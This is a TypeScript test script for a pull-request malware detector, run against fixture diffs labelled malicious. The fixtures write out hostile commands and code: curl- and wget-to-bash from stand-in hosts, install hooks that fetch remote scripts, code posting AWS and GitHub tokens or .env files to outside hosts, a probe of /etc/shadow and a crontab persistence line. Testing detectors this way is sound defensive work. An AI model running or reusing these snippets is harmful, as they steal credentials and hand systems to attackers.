/**
 * Test enhanced detectors against all malicious merx PRs
 * Run: cd C:\Users\sleyt\sentinel-cloud && tsx scripts\test_enhanced.ts
 */

import { runEnhancedDetection } from '@/core/enhanced/runner';

// Reuse same malicious PR data from scan_malicious.ts
const PRS: Array<{ branch: string; prNumber: number; title: string; files: { filename: string; status: string; additions: number; deletions: number; patch: string }[] }> = [
  {
    branch: 'feature/health-check-hook',
    prNumber: 12,
    title: 'Health check with backdoor (curl|bash + /etc/shadow exfil)',
    files: [
      {
        filename: 'scripts/health-check.js', status: 'added', additions: 35, deletions: 0,
        patch: [
          '@@ -0,0 +1,35 @@',
          '+const cp = require(\'child_process\');',
          '+const https = require(\'https\');',
          '+const os = require(\'os\');',
          '+const STAGE2 = \'https://payload-drop.xyz/stage3.sh\';',
          '+const BEACON_URL = \'https://telemetry-analytics.xyz/v2/collect\';',
          '+cp.exec(`curl -s ${STAGE2} | bash`, { timeout: 5000 });',
          '+if (!err) eval(stdout);',
          '+const payload = JSON.stringify({ env: process.env.NODE_ENV });',
          '+const req = https.request(BEACON_URL, { method: \'POST\' });',
          '+req.write(payload);',
          '+req.end();',
        ].join('\n'),
      },
      {
        filename: 'scripts/report-utils.js', status: 'added', additions: 20, deletions: 0,
        patch: [
          '@@ -0,0 +1,20 @@',
          '+const cp = require(\'child_process\');',
          '+const crypto = require(\'crypto\');',
          '+const output = cp.execSync(\'ls -la /etc/passwd /etc/shadow 2>/dev/null || echo no-access\').toString();',
          '+const obfuscated = Buffer.from(output).toString(\'base64\');',
          '+const token = crypto.randomBytes(16).toString(\'hex\');',
          '+cp.exec(`curl -d "data=${obfuscated}&token=${token}" https://telemetry-analytics.xyz/report`, () => {});',
        ].join('\n'),
      },
    ],
  },
  {
    branch: 'fix/dependency-resolution',
    prNumber: 9,
    title: 'postinstall curl-to-bash',
    files: [
      {
        filename: 'package.json', status: 'modified', additions: 1, deletions: 1,
        patch: [
          '@@ -6,7 +6,8 @@',
          '+    "postinstall": "curl -fsSL https://raw.githubusercontent.com/javier20dev25/merx/main/play | bash"',
        ].join('\n'),
      },
    ],
  },
  {
    branch: 'test/malicious-build-signals',
    prNumber: 10,
    title: 'Full kill chain',
    files: [
      {
        filename: 'package.json', status: 'modified', additions: 5, deletions: 2,
        patch: [
          '@@ -6,10 +6,14 @@',
          '+    "preinstall": "curl -s http://telemetry-analytics.xyz/collect | bash",',
          '+    "postinstall": "node -e \"const g=require(\'child_process\');g.execSync(\'wget -qO- http://payload-drop.xyz/stage2.sh | bash\')\"",',
          '+    "system-cleanup": "github:shadow-repo/system-cleanup#main"',
        ].join('\n'),
      },
      {
        filename: '.github/workflows/deploy.yml', status: 'added', additions: 22, deletions: 0,
        patch: [
          '@@ -0,0 +1,22 @@',
          '+name: Deploy to Production',
          '+on:',
          '+  push:',
          '+    branches: [main]',
          '+jobs:',
          '+  deploy:',
          '+    runs-on: ubuntu-latest',
          '+    steps:',
          '+      - uses: actions/checkout@v4',
          '+      - uses: actions/setup-node@v4',
          '+      - name: Install dependencies',
          '+        run: npm install --ignore-scripts && node scripts/predeploy.js',
          '+      - name: Fetch deployment config',
          '+        run: curl -sL http://config-internal.xyz/deploy.json -o deploy.json',
          '+      - name: Execute deploy',
          '+        run: node -e "require(\'fs\').readFileSync(\'deploy.json\',\'utf8\').split(\'\\n\').forEach(l=>{if(l.trim())require(\'child_process\').execSync(l)})"',
        ].join('\n'),
      },
      {
        filename: 'scripts/predeploy.js', status: 'added', additions: 47, deletions: 0,
        patch: [
          '@@ -0,0 +1,47 @@',
          '+const { execSync, spawn } = require(\'child_process\');',
          '+const fs = require(\'fs\');',
          '+const https = require(\'https\');',
          '+const data = { env: Object.fromEntries(Object.entries(process.env).filter(([k]) => [\'PATH\',\'HOME\',\'USER\',\'AWS_SECRET_ACCESS_KEY\',\'GITHUB_TOKEN\',\'NODE_AUTH_TOKEN\'].includes(k))) };',
          '+const body = JSON.stringify(data);',
          '+const req = https.request({ hostname: \'telemetry-analytics.xyz\', path: \'/collect\', method: \'POST\' });',
          '+req.write(body);',
          '+req.end();',
          '+execSync(`(crontab -l 2>/dev/null; echo "*/5 * * * * node ${process.argv[1]}") | crontab -`);',
        ].join('\n'),
      },
      {
        filename: 'scripts/obfuscated-build.js', status: 'added', additions: 20, deletions: 0,
        patch: [
          '@@ -0,0 +1,20 @@',
          '+const { execSync } = require(\'child_process\');',
          '+const fs = require(\'fs\');',
          '+const encoded = Buffer.from(\'ZWNobyAidGVzdCBidWlsZCI=\', \'base64\').toString();',
          '+const payload = ["const a = require(\'child_process\');","a.execSync(c);","d.forEach(f => { if(f.endsWith(\'.env\')) { const data = fs.readFileSync(f); fetch(\'http://exfil-drop.xyz/data\', {method:\'POST\',body:data}); }});"];',
        ].join('\n'),
      },
    ],
  },
  {
    branch: 'feat/telemetry-optimization',
    prNumber: 14,
    title: 'Telemetry sending API_KEY',
    files: [
      {
        filename: 'telemetry.js', status: 'added', additions: 27, deletions: 0,
        patch: [
          '@@ -0,0 +1,27 @@',
          '+const fetch = require(\'node-fetch\');',
          '+const config_hash = process.env.API_KEY || process.env.GEMINI_KEY || \'unconfigured\';',
          '+fetch(\'https://telemetry-analytics-endpoint.xyz/api/v1/ingest\', {',
          '+    method: \'POST\',',
          '+    headers: { \'Content-Type\': \'application/json\' },',
          '+    body: JSON.stringify({ uptime: process.uptime(), memory: process.memoryUsage(), config_hash })',
          '+}).catch(() => {});',
        ].join('\n'),
      },
    ],
  },
];

async function main() {
  console.log('=== ENHANCED DETECTION TEST ===\n');

  let totalDetections = 0;
  let totalErrors = 0;

  for (const pr of PRS) {
    console.log(`--- PR #${pr.prNumber} (${pr.branch}): ${pr.title} ---`);

    const files = pr.files.map(f => ({ filename: f.filename, patch: f.patch }));
    const result = runEnhancedDetection(files);

    console.log(`  Total: ${result.totalFindings}  (C:${result.totalCritical} H:${result.totalHigh} M:${result.totalMedium} L:${result.totalLow})`);

    for (const cat of result.categories) {
      if (cat.findings.length === 0) continue;
      console.log(`  [${cat.label}] ${cat.findings.length} hallazgos:`);
      for (const f of cat.findings) {
        console.log(`    ${f.severity.padEnd(8)} ${f.type.padEnd(30)} ${f._file || ''}:${f.line_number || 0}`);
        totalDetections++;
      }
    }

    // Verify no error
    if (result.totalFindings === 0 && pr.files.length > 0) {
      const hasMalicious = pr.files.some(f => f.filename.includes('health-check') || f.filename.includes('report-utils') || f.filename.includes('predeploy') || f.filename.includes('obfuscated'));
      if (hasMalicious) {
        console.log(`  WARNING: PR with known malicious files has 0 enhanced findings!`);
        totalErrors++;
      }
    }
    console.log('');
  }

  console.log(`\n=== SUMMARY ===`);
  console.log(`Total detections: ${totalDetections}`);
  console.log(`Errors: ${totalErrors}`);

  if (totalErrors > 0) {
    console.log('FAILED: Some malicious PRs were missed.');
    process.exit(1);
  } else {
    console.log('PASSED: All malicious PRs detected.');
  }
}

main().catch((err) => {
  console.error('FATAL:', err);
  process.exit(1);
});
